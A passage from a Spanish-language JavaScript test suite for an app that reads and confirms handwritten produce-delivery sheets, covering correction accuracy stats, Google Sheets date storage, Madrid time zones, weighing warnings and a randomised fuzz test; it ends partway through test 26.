    id_lectura: lec.id_lectura, codigo: 'HTORO-v9',
    cabecera: { fecha: '2026-12-20', agricultor: '42', numero_hoja: '1', sigue: 'NO' },
    campos: lec.campos, camposMeta: metas, valores: valoresInit, tocados: {},
    filasLector: [
      { fila: 1, producto: 'Rojo GGG', pale: 'EURO', x: [] },
      { fila: 2, producto: 'Rojo GG', pale: 'EURO', x: [] },
      { fila: 3, producto: 'Rojo G', pale: 'EURO', x: [] }
    ],
    filas_tachadas: [], avisos: [], agricultores: { '42': 'Finca Demo 42' }
  };
  dom.SLLeerHoja.renderHojaEnRevision(hoja);

  // 1) En fila 1 (segura), persona corrige cajas 60 -> 66 desde el input de la fila -> 1 error sin aviso
  const inpF1 = dom.document.getElementById('lhResFilas').findAll(n => n.getAttribute && n.getAttribute('data-campo-id') === 'f1c1')[0];
  inpF1.value = '66';
  inpF1.dispatchEvent('input');

  // 2) En fila 2 (toda segura), persona pulsa «No contar esta fila» -> +1 error sin aviso
  // 3) En fila 3 (tenía f3c1 dudosa), persona pulsa «No contar esta fila» -> 0 errores ni aciertos
  const btnsNoContar = dom.document.getElementById('lhResFilas').findAll(n => n.tagName === 'BUTTON' && n.textContent === 'No contar esta fila');
  assert.strictEqual(btnsNoContar.length, 3);
  btnsNoContar[1].click(); // fila 2
  btnsNoContar[2].click(); // fila 3

  await dom.SLLeerHoja.confirmarHojaActual(true);
  const res = conContextoDePrueba_('EncP7', 'ENCARGADO', () => svc.resumenLecturas({ dias: 7 }));
  // Cabecera (10 bien) + fila 1 (f1c1 error sin aviso, f1c3 bien) + fila 2 descartada toda segura (+1 error sin aviso); fila 3 descartada con duda no cuenta
  assert.strictEqual(res.errores_sin_aviso, 2, 'Debe contar 1 por 60->66 y 1 por descartar fila 2 propuesta toda segura');
  assert.strictEqual(res.campos, 13);
  assert.strictEqual(res.campos_bien, 11);
  assert.ok(res.pct_bien < 100);
});

// 20. Ronda 1 P8: Fechas y números en Google Sheets (doble con coerción real + '@' ANTES de setValues)
runTest('20. Ronda 1 (P8): formato @ ANTES de setValues y normalización al leer Date/Number en HOJAS_MUELLE y HOJAS_LINEAS', () => {
  const env = crearEntorno();
  envolverSpreadsheetComoSheetsReal(env.repo.getSpreadsheet());

  const svc = crearHojasService_({
    repository: env.repo,
    lockService: env.lockService,
    propertiesService: crearPropsMock({ AGENTE_ACTIVO: 'NO' }),
    reloj: () => new Date('2026-12-25T10:00:00Z')
  });
  svc.prepararHojasMuelle();
  env.repo.appendRecords('AGRICULTORES', [{ numero: '42', nombre: 'Finca Demo 42', activo: true }]);

  const lec1 = conContextoDePrueba_('EncP8', 'ENCARGADO', () => svc.leerHoja(crearDatosEntradaBasicos()));
  const conf1 = conContextoDePrueba_('EncP8', 'ENCARGADO', () => svc.confirmarHoja(lec1.id_lectura, {
    codigo: 'HTORO-v9', fecha: '2026-12-25', agricultor: '42', numero_hoja: '1', sigue: 'NO',
    campos: { f1c1: '20' },
    lineas: [{ fila: 1, producto: 'Rojo GGG', columna: 'CAJAS MADERA TDA', cajas: 20, kilos: 200, pale: 'EURO' }]
  }));
  assert.strictEqual(conf1.ok, true);

  // Comprobar directamente en la hoja cruda que fecha quedó como string '2026-12-25' (no Date) gracias a '@' ANTES de setValues
  const shMuelle = env.repo.getSpreadsheet().getSheetByName('HOJAS_MUELLE');
  const rawMuelle = shMuelle.getRange(2, 1, 1, shMuelle.getLastColumn()).getValues()[0];
  const colFechaIdx = shMuelle.getRange(1, 1, 1, shMuelle.getLastColumn()).getValues()[0].indexOf('fecha');
  assert.strictEqual(typeof rawMuelle[colFechaIdx], 'string', 'fecha en HOJAS_MUELLE debe guardarse como texto');
  assert.strictEqual(rawMuelle[colFechaIdx], '2026-12-25');

  // Guardar también una CARGA con fecha_entrada '16/12' y comprobar que queda como string '16/12'
  const lecCarga = conContextoDePrueba_('EncP8', 'ENCARGADO', () => svc.leerHoja(crearDatosEntradaBasicos({ codigo: 'CARGA-H-v8' })));
  const confCarga = conContextoDePrueba_('EncP8', 'ENCARGADO', () => svc.confirmarHoja(lecCarga.id_lectura, {
    codigo: 'CARGA-H-v8', fecha: '2026-12-25', agricultor: '', numero_hoja: '1', sigue: 'NO',
    campos: { f1c1: '10' },
    lineas: [{ fila: 1, producto: '1', columna: 'CAJAS', agricultor: '42', cajas: 10, fecha_entrada: '16/12', marcas: ['EURO', 'ROSA'] }]
  }));
  assert.strictEqual(confCarga.ok, true);
  const shLineas = env.repo.getSpreadsheet().getSheetByName('HOJAS_LINEAS');
  const headLin = shLineas.getRange(1, 1, 1, shLineas.getLastColumn()).getValues()[0];
  const rawLinCarga = shLineas.getRange(3, 1, 1, shLineas.getLastColumn()).getValues()[0];
  assert.strictEqual(rawLinCarga[headLin.indexOf('fecha_entrada')], '16/12');

  // Simular además una fila heredada donde Sheets SÍ tenía Date y Number en HOJAS_MUELLE y HOJAS_LINEAS
  shMuelle.rows[1][colFechaIdx] = new Date(Date.UTC(2026, 11, 25, 0, 0, 0));
  shMuelle.rows[1][shMuelle.rows[0].indexOf('agricultor')] = 42;
  shMuelle.rows[1][shMuelle.rows[0].indexOf('numero_hoja')] = 1;
  shLineas.rows[2][headLin.indexOf('fecha_entrada')] = new Date(Date.UTC(2026, 11, 16, 0, 0, 0));
  env.repo.clearCache();

  // apiListarHojas sigue mostrando las hojas y normaliza fecha a yyyy-MM-dd
  const listadas = conContextoDePrueba_('EncP8', 'ENCARGADO', () => svc.listarHojas({ desde: '2026-12-18', hasta: '2026-12-25' }));
  assert.strictEqual(listadas.length, 2, 'apiListarHojas debe mostrar las hojas aunque lleguen como Date');
  assert.strictEqual(listadas.find(h => h.codigo === 'HTORO-v9').fecha, '2026-12-25');
  assert.strictEqual(env.repo.getHojasLineas()[1].fecha_entrada, '16/12', 'fecha_entrada Date debe normalizarse a DD/MM');

  // Confirmar hoja 2 del mismo día/agricultor: NO debe avisar «Falta la hoja 1.» aunque la 1 tuviera Date y números
  const lec2 = conContextoDePrueba_('EncP8', 'ENCARGADO', () => svc.leerHoja(crearDatosEntradaBasicos()));
  const conf2 = conContextoDePrueba_('EncP8', 'ENCARGADO', () => svc.confirmarHoja(lec2.id_lectura, {
    codigo: 'HTORO-v9', fecha: '2026-12-25', agricultor: '42', numero_hoja: '2', sigue: 'NO',
    campos: { f1c1: '15' },
    lineas: [{ fila: 1, producto: 'Rojo GGG', columna: 'CAJAS MADERA TDA', cajas: 15, kilos: 150, pale: 'EURO' }]
  }));
  assert.strictEqual(conf2.ok, true, 'Hoja 2 debe encontrar la hoja 1 sin falso aviso «Falta la hoja 1.»');
});

// 21. Ronda 1 P9: Horas en Europe/Madrid (aviso duplicada y nombre de foto en Drive)
runTest('21. Ronda 1 (P9): aviso de hoja repetida y nombre de foto usan hora de Europe/Madrid (invierno +1 y verano +2)', () => {
  const driveInv = crearDriveMock();
  const { svc: svcInv } = crearServicioPrueba({
    propsInicial: { AGENTE_ACTIVO: 'NO' },
    driveApp: driveInv,
    hoy: '2026-12-25T10:00:00Z',
    agricultores: [{ numero: '42', nombre: 'Finca 42', activo: true }]
  });
  const lecInv = conContextoDePrueba_('EncP9', 'ENCARGADO', () => svcInv.leerHoja(crearDatosEntradaBasicos()));
  assert.match(driveInv._archivos[0].nombre, /^2026-12-25_1100_HTORO-v9_LEC-.*\.jpg$/, '10:00Z en invierno debe ser 1100 en Madrid');

  const payload = {
    codigo: 'HTORO-v9', fecha: '2026-12-25', agricultor: '42', numero_hoja: '1', sigue: 'NO',
    campos: { f1c1: '20' },
    lineas: [{ fila: 1, producto: 'Rojo GGG', columna: 'CAJAS MADERA TDA', cajas: 20, kilos: 200, pale: 'EURO' }]
  };
  conContextoDePrueba_('EncP9', 'ENCARGADO', () => svcInv.confirmarHoja(lecInv.id_lectura, payload));
  const lecDup = conContextoDePrueba_('EncP9', 'ENCARGADO', () => svcInv.leerHoja(crearDatosEntradaBasicos()));
  const rDup = conContextoDePrueba_('EncP9', 'ENCARGADO', () => svcInv.confirmarHoja(lecDup.id_lectura, payload, { aceptar_avisos: false }));
  assert.strictEqual(rDup.errorCode, 'HOJA_CON_AVISOS');
  assert.ok(rDup.avisos.includes('Esta hoja ya está guardada el 25/12 a las 11:00.'), `Recibido: ${JSON.stringify(rDup.avisos)}`);

  // Verano (CEST = UTC+2): 2026-07-15T10:00:00Z -> 12:00 Madrid
  const driveVer = crearDriveMock();
  const { svc: svcVer } = crearServicioPrueba({
    propsInicial: { AGENTE_ACTIVO: 'NO' },
    driveApp: driveVer,
    hoy: '2026-07-15T10:00:00Z'
  });
  conContextoDePrueba_('EncP9', 'ENCARGADO', () => svcVer.leerHoja(crearDatosEntradaBasicos()));
  assert.match(driveVer._archivos[0].nombre, /^2026-07-15_1200_HTORO-v9_LEC-.*\.jpg$/, '10:00Z en verano debe ser 1200 en Madrid');
});

// 22. Ronda 1 P10: Lo seguro también se ve y se corrige (ENTRADA-OTROS, CARGA con X, CAMBIOS y Palé en entradas)
runTest('22. Ronda 1 (P10): agricultor y fecha de entrada editables en ENTRADA-OTROS/CARGA/CAMBIOS, X visibles en CARGA y palé editable en entradas', async () => {
  let enviado = null;
  const dom = crearDomLeerHoja({
    SLBridge: {
      call(fn, id, payload) {
        if (fn === 'apiConfirmarHoja') { enviado = payload; return Promise.resolve({ ok: true }); }
        return Promise.resolve([]);
      }
    }
  });

  // a) ENTRADA-OTROS: agricultor por fila y palé editable
  const hojaOtros = {
    id_lectura: 'LEC-OTROS', codigo: 'ENTRADA-OTROS-v8',
    cabecera: { fecha: '2026-12-20', agricultor: '', numero_hoja: '1', sigue: 'NO' },
    campos: { f10c1: { a: '76', b: '76', p: '76', d: false }, f10c2: { a: '12', b: '12', p: '12', d: false } },
    camposMeta: [
      { id: 'f10c1', tipo: 'agricultor', fila: 10, columna: 'AGRICULTOR Nº' },
      { id: 'f10c2', tipo: 'cajas', fila: 10, columna: 'CAJAS' }
    ],
    valores: { f10c1: '76', f10c2: '12' }, tocados: {},
    filasLector: [{ fila: 10, producto: 'Primagusto IFCO', pale: 'EURO', x: [] }],
    filas_tachadas: [], avisos: [], agricultores: { '76': 'Finca 76', '88': 'Finca 88' }
  };
  dom.SLLeerHoja.renderHojaEnRevision(hojaOtros);
  const inpAgOtros = dom.document.getElementById('lhResFilas').findAll(n => n.getAttribute && n.getAttribute('data-campo-id') === 'f10c1')[0];
  const selPaleOtros = dom.document.getElementById('lhResFilas').findAll(n => n.getAttribute && n.getAttribute('data-pale-fila') === '10')[0];
  assert.ok(inpAgOtros && selPaleOtros);
  inpAgOtros.value = '88'; inpAgOtros.dispatchEvent('input');
  selPaleOtros.value = 'GRANDE'; selPaleOtros.dispatchEvent('change');
  await dom.SLLeerHoja.confirmarHojaActual(true);
  assert.strictEqual(enviado.lineas[0].agricultor, '88');
  assert.strictEqual(enviado.lineas[0].pale, 'GRANDE');

  // b) CARGA: agricultor, fecha_entrada editables y marcas X visibles
  const hojaCarga = {
    id_lectura: 'LEC-CARGA', codigo: 'CARGA-H-v8',
    cabecera: { fecha: '2026-12-20', agricultor: '', numero_hoja: '1', sigue: 'NO' },
    campos: {
      f1c3: { a: '24', b: '24', p: '24', d: false },
      f1c4: { a: '42', b: '42', p: '42', d: false },
      f1c5: { a: '16/12', b: '16/12', p: '16/12', d: false }
    },
    camposMeta: [
      { id: 'f1c3', tipo: 'cajas', fila: 1, columna: 'CAJAS' },
      { id: 'f1c4', tipo: 'agricultor', fila: 1, columna: 'AGRI- CULTOR Nº' },
      { id: 'f1c5', tipo: 'fecha', fila: 1, columna: 'FECHA ENTRADA DÍA/MES' }
    ],
    valores: { f1c3: '24', f1c4: '42', f1c5: '16/12' }, tocados: {},
    filasLector: [{ fila: 1, producto: '1', pale: '', x: ['EURO', 'ROSA SABOR', 'GG', 'MADERA TDA'] }],
    filas_tachadas: [], avisos: [], agricultores: { '42': 'Finca 42', '55': 'Finca 55' }
  };
  dom.SLLeerHoja.renderHojaEnRevision(hojaCarga);
  const filasDom = dom.document.getElementById('lhResFilas');
  assert.ok(filasDom.textContent.includes('ROSA SABOR') && filasDom.textContent.includes('MADERA TDA'), 'Marcas X deben verse en CARGA');
  const inpAgC = filasDom.findAll(n => n.getAttribute && n.getAttribute('data-campo-id') === 'f1c4')[0];
  const inpFecC = filasDom.findAll(n => n.getAttribute && n.getAttribute('data-campo-id') === 'f1c5')[0];
  inpAgC.value = '55'; inpAgC.dispatchEvent('input');
  inpFecC.value = '18/12'; inpFecC.dispatchEvent('input');
  await dom.SLLeerHoja.confirmarHojaActual(true);
  assert.strictEqual(enviado.lineas[0].agricultor, '55');
  assert.strictEqual(enviado.lineas[0].fecha_entrada, '18/12');
  assert.deepStrictEqual(enviado.lineas[0].marcas, ['EURO', 'ROSA SABOR', 'GG', 'MADERA TDA']);
});

// 23. Ronda 1 P11: Productos que no se pesan no avisan «faltan los kilos» aunque el cliente no envíe sin_kilos_gris
runTest('23. Ronda 1 (P11): constante de servidor evita aviso «faltan los kilos» en Primagusto, Cocktail 10x300, Rosa 500 y Japi 500/650/750 g', () => {
  const ctx = {
    hoyIso: '2026-12-20',
    agricultores: [{ numero: '42', nombre: 'Ag 42', activo: true }],
    hojasConfirmadas: [],
    lineasConfirmadas: []
  };
  const noPesan = [
    { codigo: 'ENTRADA-OTROS-v8', producto: 'Primagusto IFCO' },
    { codigo: 'ENTRADA-OTROS-v8', producto: 'Cocktail 10x300' },
    { codigo: 'ROSA-v1', producto: 'Rosa 500 caja EPS 106' },
    { codigo: 'JAPI-v1', producto: 'Japi 500 g caja de 500 g' },
    { codigo: 'JAPI-v1', producto: 'Japi 650 g caja de 650 g' },
    { codigo: 'JAPI-v1', producto: 'Japi 750 g caja de 750 g' }
  ];
  for (const caso of noPesan) {
    const r = nucleo.comprobarHojaConfirmacion_({
      codigo: caso.codigo, fecha: '2026-12-20', agricultor: '42', numero_hoja: '1', sigue: 'NO',
      lineas: [{ fila: 10, producto: caso.producto, columna: 'CAJAS', agricultor: '42', cajas: 15, kilos: 0, pale: 'EURO' }]
    }, ctx);
    assert.strictEqual(r.avisos.some(a => /faltan los kilos/i.test(a)), false, `No debe avisar kilos en ${caso.codigo} / ${caso.producto}`);
  }

  // En los que SÍ se pesan, sigue avisando con el producto
  const rPesa = nucleo.comprobarHojaConfirmacion_({
    codigo: 'ROSA-v1', fecha: '2026-12-20', agricultor: '42', numero_hoja: '1', sigue: 'NO',
    lineas: [{ fila: 1, producto: 'Rosa caja EPS 104', columna: 'CAJAS', cajas: 15, kilos: 0, pale: 'EURO' }]
  }, ctx);
  assert.ok(rPesa.avisos.includes('Fila 1 (Rosa caja EPS 104): faltan los kilos.'));
});

// 24. Ronda 1 P12: «Añadir fila» solo ofrece columnas de cajas, nombre legible de plantilla y avisos con producto
runTest('24. Ronda 1 (P12): Añadir fila solo ofrece columnas de cajas, título legible «Huevo de Toro» y código en pequeño', () => {
  const dom = crearDomLeerHoja();
  dom.sandbox.window.PLANTILLAS_HOJAS = {
    'HTORO-v9': {
      cols: ['PRODUCTO', 'CAJAS MADERA TDA', 'CAJAS MADERA BLANCA', 'KG BRUTOS', 'PALÉ (RODEAR)'],
      filas: [[{ t: 'Rojo GGG' }]]
    },
    'CAMBIOS-v5': {
      cols: ['DE (LO QUE HABÍA)', 'A (LO QUE QUEDA)', 'CAJAS USADAS', 'CAJAS HECHAS', 'DESTRÍO CAJAS', '¿DE QUIÉN ERA? Nº DE LA CHULETA', '¿QUÉ DÍA ENTRÓ? DÍA / MES'],
      filas: [[{ t: 'Moresco G' }]]
    }
  };
  dom.SLLeerHoja.renderHojaEnRevision({
    id_lectura: 'LEC-P12', codigo: 'HTORO-v9',
    cabecera: { fecha: '2026-12-20', agricultor: '42', numero_hoja: '1', sigue: 'NO' },
    campos: {}, camposMeta: [], valores: {}, tocados: {},
    filasLector: [{ fila: 1, producto: 'Rojo GGG', pale: 'EURO', x: [] }],
    filas_tachadas: [], avisos: [], agricultores: {}
  });
  assert.strictEqual(dom.document.getElementById('lhResCodigo').textContent, 'Huevo de Toro');
  assert.strictEqual(dom.document.getElementById('lhResCodigoPeq').textContent, 'HTORO-v9');
  const colsHtoro = dom.document.getElementById('lhAnadirCol').children.map(o => o.value);
  assert.deepStrictEqual(colsHtoro, ['CAJAS MADERA TDA', 'CAJAS MADERA BLANCA']);

  dom.SLLeerHoja.renderHojaEnRevision({
    id_lectura: 'LEC-P12b', codigo: 'CAMBIOS-v5',
    cabecera: { fecha: '2026-12-20', agricultor: '', numero_hoja: '1', sigue: 'NO' },
    campos: {}, camposMeta: [], valores: {}, tocados: {},
    filasLector: [{ fila: 1, producto: 'Moresco G', pale: '', x: [] }],
    filas_tachadas: [], avisos: [], agricultores: {}
  });
  assert.strictEqual(dom.document.getElementById('lhResCodigo').textContent, 'Hoja de cambios');
  const colsCambios = dom.document.getElementById('lhAnadirCol').children.map(o => o.value);
  assert.deepStrictEqual(colsCambios, ['CAJAS USADAS']);
});

// 25. Ronda 1 Fuzz aleatorio: 200 hojas de los tres tipos; editar una casilla cualquiera desde duda o fila
//     guarda exactamente lo que se ve sin alterar ningún otro dato
runTest('25. Ronda 1 (Fuzz 200 hojas): corregir cualquier casilla desde duda o fila guarda lo exacto sin tocar nada más', async () => {
  let seed = 20261225;
  const rnd = () => { seed = (seed * 1664525 + 1013904223) >>> 0; return seed / 4294967296; };
  const rndInt = (a, b) => a + Math.floor(rnd() * (b - a + 1));

  let enviado = null;
  const dom = crearDomLeerHoja({
    SLBridge: {
      call(fn, id, payload) {
        if (fn === 'apiConfirmarHoja') { enviado = payload; return Promise.resolve({ ok: true }); }
        return Promise.resolve([]);
      }
    }
  });

  const tiposCiclo = ['ENTRADA', 'ENTRADA_2COL', 'ENTRADA_OTROS', 'CARGA', 'CAMBIOS'];

  for (let i = 0; i < 200; i++) {
    const modo = tiposCiclo[i % tiposCiclo.length];
    const dia = String(rndInt(10, 26)).padStart(2, '0');
    const mes = '12';
    const agCab = String(rndInt(10, 99));
    const hojaN = String(rndInt(1, 3));

    const metas = [
      { id: 'cab0', tipo: 'digito', campo: 'fecha', posicion: 0 },
      { id: 'cab1', tipo: 'digito', campo: 'fecha', posicion: 1 },
      { id: 'cab2', tipo: 'digito', campo: 'fecha', posicion: 2 },
      { id: 'cab3', tipo: 'digito', campo: 'fecha', posicion: 3 }
    ];
    const valores = { cab0: dia[0], cab1: dia[1], cab2: mes[0], cab3: mes[1] };
    let codigo = 'HTORO-v9';
    let filasLector = [];

    if (modo !== 'CARGA') {
      metas.push({ id: 'cab4', tipo: 'digito', campo: 'fecha', posicion: 4 });
      metas.push({ id: 'cab5', tipo: 'digito', campo: 'fecha', posicion: 5 });
      valores.cab4 = '2'; valores.cab5 = '6';
    }
    if (modo === 'ENTRADA' || modo === 'ENTRADA_2COL') {
      metas.push({ id: 'cab6', tipo: 'digito', campo: 'agricultor', posicion: 0 });
      metas.push({ id: 'cab7', tipo: 'digito', campo: 'agricultor', posicion: 1 });
      metas.push({ id: 'cab8', tipo: 'digito', campo: 'hoja', posicion: 0 });
      metas.push({ id: 'sigue', tipo: 'rodeado' });
      valores.cab6 = agCab[0]; valores.cab7 = agCab[1]; valores.cab8 = hojaN; valores.sigue = 'NO';
      codigo = 'HTORO-v9';
      const cj1 = String(rndInt(5, 80));
      const kg1 = String(rndInt(60, 900));
      metas.push({ id: 'f1c1', tipo: 'cajas', fila: 1, columna: 'CAJAS MADERA TDA' });
      valores.f1c1 = cj1;
      if (modo === 'ENTRADA_2COL') {
        metas.push({ id: 'f1c2', tipo: 'cajas', fila: 1, columna: 'CAJAS MADERA BLANCA' });
        valores.f1c2 = String(rndInt(5, 60));
      }
      metas.push({ id: 'f1c3', tipo: 'kilos', fila: 1, columna: 'KG BRUTOS' });
      valores.f1c3 = kg1;
      filasLector = [{ fila: 1, producto: 'Rojo GGG', pale: 'EURO', x: [] }];
    } else if (modo === 'ENTRADA_OTROS') {
      codigo = 'ENTRADA-OTROS-v8';
      metas.push({ id: 'cab6', tipo: 'digito', campo: 'hoja', posicion: 0 });
      valores.cab6 = hojaN;
      metas.push({ id: 'f2c1', tipo: 'agricultor', fila: 2, columna: 'AGRICULTOR Nº' });
      metas.push({ id: 'f2c2', tipo: 'cajas', fila: 2, columna: 'CAJAS' });
      metas.push({ id: 'f2c3', tipo: 'kilos', fila: 2, columna: 'KG BRUTOS' });
      valores.f2c1 = String(rndInt(11, 95));
      valores.f2c2 = String(rndInt(5, 70));
      valores.f2c3 = String(rndInt(50, 700));
      filasLector = [{ fila: 2, producto: 'Rama granel', pale: 'GRANDE', x: [] }];
    } else if (modo === 'CARGA') {
      codigo = 'CARGA-H-v8';
      metas.push({ id: 'cab4', tipo: 'digito', campo: 'hoja', posicion: 0 });
      valores.cab4 = hojaN;
      metas.push({ id: 'f1c3', tipo: 'cajas', fila: 1, columna: 'CAJAS' });
      metas.push({ id: 'f1c4', tipo: 'agricultor', fila: 1, columna: 'AGRI- CULTOR Nº' });
      metas.push({ id: 'f1c5', tipo: 'fecha', fila: 1, columna: 'FECHA ENTRADA DÍA/MES' });
      valores.f1c3 = String(rndInt(5, 80));
      valores.f1c4 = String(rndInt(11, 95));
      valores.f1c5 = `${String(rndInt(10, 20)).padStart(2, '0')}/12`;
      filasLector = [{ fila: 1, producto: '1', pale: '', x: ['EURO', 'ROSA'] }];
    } else {
      codigo = 'CAMBIOS-v5';
      metas.push({ id: 'cab6', tipo: 'digito', campo: 'hoja', posicion: 0 });
      valores.cab6 = hojaN;
      metas.push({ id: 'f1c2', tipo: 'cajas', fila: 1, columna: 'CAJAS USADAS' });
      metas.push({ id: 'f1c3', tipo: 'cajas', fila: 1, columna: 'CAJAS HECHAS' });
      metas.push({ id: 'f1c4', tipo: 'cajas', fila: 1, columna: 'DESTRÍO CAJAS' });
      metas.push({ id: 'f1c5', tipo: 'agricultor', fila: 1, columna: '¿DE QUIÉN ERA? Nº DE LA CHULETA' });
      metas.push({ id: 'f1c6', tipo: 'fecha', fila: 1, columna: '¿QUÉ DÍA ENTRÓ? DÍA / MES' });
      valores.f1c2 = String(rndInt(10, 80));
      valores.f1c3 = String(rndInt(8, 75));
      valores.f1c4 = String(rndInt(1, 5));
      valores.f1c5 = String(rndInt(11, 95));
      valores.f1c6 = `${String(rndInt(10, 20)).padStart(2, '0')}/12`;
      filasLector = [{ fila: 1, producto: 'Moresco G', pale: '', x: [] }];
    }

    // Elegir una casilla al azar para marcar como duda o editar desde fila
    const objetivo = metas[rndInt(0, metas.length - 1)];
    const editarDesdeDuda = rnd() < 0.5 || !objetivo.fila;
    const campos = {};
    metas.forEach(m => {
      campos[m.id] = { a: valores[m.id], b: valores[m.id], p: valores[m.id], d: editarDesdeDuda && m.id === objetivo.id };
    });

    const hoja = {
      id_lectura: 'LEC-FUZZ-' + i,
      codigo,
      cabecera: { fecha: `2026-${mes}-${dia}`, agricultor: agCab, numero_hoja: hojaN, sigue: 'NO' },
      campos,
      camposMeta: metas,
      valores: Object.assign({}, valores),
      tocados: {},
      filasLector,
      filas_tachadas: [],
      avisos: [],
      agricultores: {}
    };

    dom.SLLeerHoja.renderHojaEnRevision(hoja);

    // Calcular un valor nuevo válido y distinto para el campo objetivo
    let nuevoVal;
    if (objetivo.tipo === 'digito') {
      if (objetivo.campo === 'fecha' && objetivo.posicion === 0) nuevoVal = valores[objetivo.id] === '1' ? '2' : '1';
      else if (objetivo.campo === 'fecha' && objetivo.posicion === 2) nuevoVal = '1';
      else if (objetivo.campo === 'fecha' && objetivo.posicion === 3) nuevoVal = valores[objetivo.id] === '1' ? '2' : '1';
      else if (objetivo.campo === 'hoja') nuevoVal = valores[objetivo.id] === '1' ? '2' : '1';
      else nuevoVal = String((Number(valores[objetivo.id]) + 1) % 9 + 1);
    } else if (objetivo.tipo === 'rodeado') {
      nuevoVal = valores[objetivo.id] === 'SI' ? 'NO' : 'SI';
    } else if (objetivo.tipo === 'fecha') {
      nuevoVal = valores[objetivo.id] === '15/12' ? '14/12' : '15/12';
    } else {
      nuevoVal = String(Number(valores[objetivo.id]) + 3);
    }

    const antes = Object.assign({}, valores);
    const esperadoValores = Object.assign({}, antes, { [objetivo.id]: nuevoVal });

    if (editarDesdeDuda) {
      const inpD = dom.document.getElementById('lhRevDudas').findAll(n => n.getAttribute && n.getAttribute('data-duda-id') === objetivo.id)[0];
      assert.ok(inpD, `Falta input de duda ${objetivo.id} en iteración ${i}`);
      inpD.value = nuevoVal;
      inpD.dispatchEvent('input');
    } else {
      const inpF = dom.document.getElementById('lhResFilas').findAll(n => n.getAttribute && n.getAttribute('data-campo-id') === objetivo.id)[0];
      assert.ok(inpF, `Falta input de fila ${objetivo.id} en iteración ${i}`);
      inpF.value = nuevoVal;
      inpF.dispatchEvent('input');
    }

    enviado = null;
    await dom.SLLeerHoja.confirmarHojaActual(true);
    assert.ok(enviado, `Iteración ${i} (${modo}) debe enviar payload`);

    // 1) Ningún otro campo cambió en campos enviados
    assert.deepStrictEqual(JSON.parse(JSON.stringify(enviado.campos)), esperadoValores, `Iteración ${i} (${modo}, obj=${objetivo.id}): campos alterados`);

    // 2) Cabecera enviada coincide exactamente con derivarCabecera sobre esperadoValores
    const cabEsperada = dom.SLLeerHoja.derivarCabecera(hoja);
    assert.strictEqual(enviado.fecha, cabEsperada.fecha);
    assert.strictEqual(enviado.agricultor, cabEsperada.agricultor);
    assert.strictEqual(enviado.numero_hoja, cabEsperada.numero_hoja);
    assert.strictEqual(enviado.sigue, cabEsperada.sigue);

    // 3) Líneas enviadas coinciden exactamente con los valores de fila
    if (modo === 'ENTRADA_2COL') {
      assert.strictEqual(enviado.lineas.length, 2);
      assert.strictEqual(enviado.lineas[0].cajas, esperadoValores.f1c1);
      assert.strictEqual(enviado.lineas[1].cajas, esperadoValores.f1c2);
      assert.strictEqual(enviado.lineas[0].kilos, esperadoValores.f1c3);
      assert.strictEqual(enviado.lineas[1].kilos, '');
    } else if (modo === 'ENTRADA') {
      assert.strictEqual(enviado.lineas[0].cajas, esperadoValores.f1c1);
      assert.strictEqual(enviado.lineas[0].kilos, esperadoValores.f1c3);
    } else if (modo === 'ENTRADA_OTROS') {
      assert.strictEqual(enviado.lineas[0].agricultor, esperadoValores.f2c1);
      assert.strictEqual(enviado.lineas[0].cajas, esperadoValores.f2c2);
      assert.strictEqual(enviado.lineas[0].kilos, esperadoValores.f2c3);
    } else if (modo === 'CARGA') {
      assert.strictEqual(enviado.lineas[0].cajas, esperadoValores.f1c3);
      assert.strictEqual(enviado.lineas[0].agricultor, esperadoValores.f1c4);
      assert.strictEqual(enviado.lineas[0].fecha_entrada, esperadoValores.f1c5);
    } else {
      assert.strictEqual(enviado.lineas[0].cajas, esperadoValores.f1c2);
      assert.strictEqual(enviado.lineas[0].cajas_hechas, esperadoValores.f1c3);
      assert.strictEqual(enviado.lineas[0].destrio, esperadoValores.f1c4);
      assert.strictEqual(enviado.lineas[0].agricultor, esperadoValores.f1c5);
      assert.strictEqual(enviado.lineas[0].fecha_entrada, esperadoValores.f1c6);
    }

    // 4) Suma visible coincide con suma real de cajas enviadas
    const sumaReal = enviado.lineas.reduce((acc, l) => acc + (Number(l.cajas) || 0), 0);
    assert.ok(dom.document.getElementById('lhRevSumas').textContent.includes('Total: ' + sumaReal + ' '));
  }
});

// ============================================================================
// RONDA DE CORRECCIÓN 2 (PUNTOS 1 A 5 + 11 PLANTILLAS VIGENTES DE lector-hojas.html)
// ============================================================================

function cargarPlantillasRealesLector() {
  const html = fs.readFileSync(path.join(SRC_DIR, 'ui', 'lector-hojas.html'), 'utf8');
  const ctx = {};
  vm.runInNewContext('(function(self){' + html.replace(/<\/?script[^>]*>/gi, '') + '})(this)', ctx);
  return ctx.PLANTILLAS_HOJAS;
}

const PLANTILLAS_VIGENTES_11 = [
  'HTORO-v9', 'ROSASABOR-v1', 'ROSA-v1', 'JAPONES-v1', 'JAPI-v1',
  'VOLLEY-v1', 'AZUL-v1', 'MORESCO-v1', 'ENTRADA-OTROS-v8',
  'CARGA-H-v8', 'CAMBIOS-v5'
];

// 26. Ronda 2 P1: Cifras de cabecera que el lector no ve (agricultor 242, fecha 02/01/27 sin 0, excepción año vacío)
runTest('26. Ronda 2 (P1): cifras de cabecera faltantes no corren dígitos, salen en Para revisar y guardan tal cual se escribe', async () => {
  const PLANTILLAS = cargarPlantillasRealesLector();

  // a) 02/01/27 sin cab0 y agricultor 242 sin cab6: no corre cifras, cab0 y cab6 salen dudosos, escribir en cabecera guarda exacto
  const camposLeidos = [
    { id: 'cab1', tipo: 'digito', campo: 'fecha', posicion: 1 },
    { id: 'cab2', tipo: 'digito', campo: 'fecha', posicion: 2 },
    { id: 'cab3', tipo: 'digito', campo: 'fecha', posicion: 3 },
    { id: 'cab4', tipo: 'digito', campo: 'fecha', posicion: 4 },
    { id: 'cab5', tipo: 'digito', campo: 'fecha', posicion: 5 },
    { id: 'cab7', tipo: 'digito', campo: 'agricultor', posicion: 1 },
    { id: 'cab8', tipo: 'digito', campo: 'agricultor', posicion: 2 },
    { id: 'cab9', tipo: 'digito', campo: 'hoja', posicion: 0 },
    { id: 'f1c1', tipo: 'cajas', fila: 1, columna: 'CAJAS MADERA TDA' },
    { id: 'f1c3', tipo: 'kilos', fila: 1, columna: 'KG BRUTOS' }
  ];
  const respIa = [
    { id: 'cab1', valor: '2', seguro: true, tachado: false },
    { id: 'cab2', valor: '0', seguro: true, tachado: false },
    { id: 'cab3', valor: '1', seguro: true, tachado: false },
    { id: 'cab4', valor: '2', seguro: true, tachado: false },
    { id: 'cab5', valor: '7', seguro: true, tachado: false },
    { id: 'cab7', valor: '4', seguro: true, tachado: false },
    { id: 'cab8', valor: '2', seguro: true, tachado: false },
